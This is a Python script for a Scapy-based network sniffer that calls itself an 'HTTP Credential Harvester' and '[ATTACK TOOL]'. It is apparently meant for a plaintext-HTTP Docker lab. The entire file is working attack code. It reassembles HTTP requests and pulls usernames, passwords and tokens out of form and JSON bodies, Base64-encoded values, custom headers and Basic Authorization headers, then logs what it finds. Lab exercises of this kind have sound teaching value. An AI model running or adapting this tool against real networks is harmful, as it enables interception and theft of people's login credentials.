import argparse
import queue
import threading

from scapy.all import sniff, IP, TCP

from http_inspect import (
    HttpRequestAssembler,
    current_time,
    get_flow_key,
    get_packet_bytes,
    log_writer,
    parse_form_text,
    parse_http_request,
    parse_json_text,
    try_base64_decode,
)


USERNAME_KEYS = {
    "username", "user", "login", "email", "userid", "account"
}

SECRET_KEYS = {
    "password", "pass", "passwd", "pwd", "passcode", "secret", "token"
}

HEADER_KEYS_TO_CHECK = {
    "x-data", "x-debug-info", "authorization"
}


def collect_credentials(fields, source_name):
    usernames = {}
    secrets = {}

    for key, value in fields.items():
        clean_key = key.lower().strip()

        if clean_key in USERNAME_KEYS:
            usernames[key] = value

        if clean_key in SECRET_KEYS:
            secrets[key] = value

    if not usernames and not secrets:
        return None

    return {
        "source": source_name,
        "user_fields": usernames,
        "secret_fields": secrets
    }


def inspect_fields(fields, source_name):
    findings = []

    normal_result = collect_credentials(fields, source_name)

    if normal_result:
        findings.append(normal_result)

    for key, value in fields.items():
        decoded_value = try_base64_decode(value)

        if not decoded_value:
            continue

        decoded_form_fields = parse_form_text(decoded_value)
        decoded_json_fields = parse_json_text(decoded_value)

        if decoded_form_fields:
            result = collect_credentials(
                decoded_form_fields,
                f"{source_name}:base64_form_field:{key}"
            )

            if result:
                findings.append(result)

        if decoded_json_fields:
            result = collect_credentials(
                decoded_json_fields,
                f"{source_name}:base64_json_field:{key}"
            )

            if result:
                findings.append(result)

        clean_key = key.lower().strip()

        if clean_key in USERNAME_KEYS:
            findings.append({
                "source": f"{source_name}:base64_value:{key}",
                "user_fields": {key: decoded_value},
                "secret_fields": {}
            })

        if clean_key in SECRET_KEYS:
            findings.append({
                "source": f"{source_name}:base64_value:{key}",
                "user_fields": {},
                "secret_fields": {key: decoded_value}
            })

    return findings


def inspect_headers(headers):
    findings = []

    for key, value in headers.items():
        clean_key = key.lower().strip()

        if clean_key not in HEADER_KEYS_TO_CHECK:
            continue

        if clean_key == "authorization" and value.lower().startswith("basic "):
            encoded_part = value.split(" ", 1)[1].strip()
            decoded = try_base64_decode(encoded_part)

            if decoded and ":" in decoded:
                username, password = decoded.split(":", 1)

                findings.append({
                    "source": "header:authorization_basic",
                    "user_fields": {"basic_username": username},
                    "secret_fields": {"basic_password": password}
                })

        decoded_header = try_base64_decode(value)

        if decoded_header:
            decoded_fields = parse_form_text(decoded_header)
            result = collect_credentials(
                decoded_fields,
                f"header:{key}:base64_form"
            )

            if result:
                findings.append(result)

    return findings


def find_all_credentials(request):
    findings = []

    body_form_fields = parse_form_text(request["body"])
    body_json_fields = parse_json_text(request["body"])

    findings.extend(inspect_fields(body_form_fields, "body_form"))
    findings.extend(inspect_fields(body_json_fields, "body_json"))
    findings.extend(inspect_headers(request["headers"]))

    return findings


def report_request(packet, request, log_queue, show_body):
    findings = find_all_credentials(request)

    if not findings:
        return

    event = {
        "timestamp": current_time(),
        "tool": "HTTP Credential Harvester",
        "event": "possible_credentials_harvested",
        "source_ip": packet[IP].src,
        "source_port": packet[TCP].sport,
        "destination_ip": packet[IP].dst,
        "destination_port": packet[TCP].dport,
        "http_method": request["method"],
        "host": request["host"],
        "path": request["path"],
        "findings": findings
    }

    if show_body:
        event["raw_body"] = request["body"]

    print()
    print("=" * 70)
    print("[ATTACK TOOL] Possible HTTP credentials harvested")
    print("-" * 70)
    print(f"From : {event['source_ip']}:{event['source_port']}")
    print(f"To   : {event['destination_ip']}:{event['destination_port']}")
    print(f"Path : {request['method']} {request['path']}")
    print(f"Data : {findings}")
    print("=" * 70, flush=True)

    log_queue.put(event)


def handle_packet(packet, assembler, log_queue, show_body):
    if not (packet.haslayer(IP) and packet.haslayer(TCP)):
        return

    payloads = assembler.feed(get_flow_key(packet), get_packet_bytes(packet))

    for payload in payloads:
        request = parse_http_request(payload)

        if request is not None:
            report_request(packet, request, log_queue, show_body)


def start_sniffer(interface, port, log_queue, show_body):
    assembler = HttpRequestAssembler()

    print()
    print("=" * 70)
    print("[ATTACK TOOL] HTTP Credential Harvester started")
    print("-" * 70)
    print(f"Interface : {interface}")
    print(f"TCP Port  : {port}")
    print("Features  : normal fields, pwd evasion, Base64, JSON, headers")
    print("Status    : Waiting for HTTP credential traffic...")
    print("=" * 70, flush=True)

    sniff(
        iface=interface,
        filter=f"tcp port {port}",
        prn=lambda packet: handle_packet(packet, assembler, log_queue, show_body),
        store=False
    )


def main():
    parser = argparse.ArgumentParser(
        description="HTTP credential harvester for the plaintext-HTTP Docker lab"
    )

    parser.add_argument("--interface", default="eth0", help="Network interface")
    parser.add_argument("--port", type=int, default=5000, help="TCP port")
    parser.add_argument(
        "--log",
        default="logs/attack_log.jsonl",
        help="Path to the JSON Lines log file"
    )
    parser.add_argument(
        "--show-body",
        action="store_true",
        help="Save raw HTTP body in the log"
    )

    args = parser.parse_args()

    log_queue = queue.Queue()

    writer = threading.Thread(
        target=log_writer,
        args=(args.log, log_queue),
        daemon=True
    )

    writer.start()

    try:
        start_sniffer(args.interface, args.port, log_queue, args.show_body)

    except KeyboardInterrupt:
        print()
        print("[ATTACK TOOL] Stopping...")
        log_queue.put("STOP")
        writer.join(timeout=2)
        print("[ATTACK TOOL] Stopped cleanly")


if __name__ == "__main__":
    main()
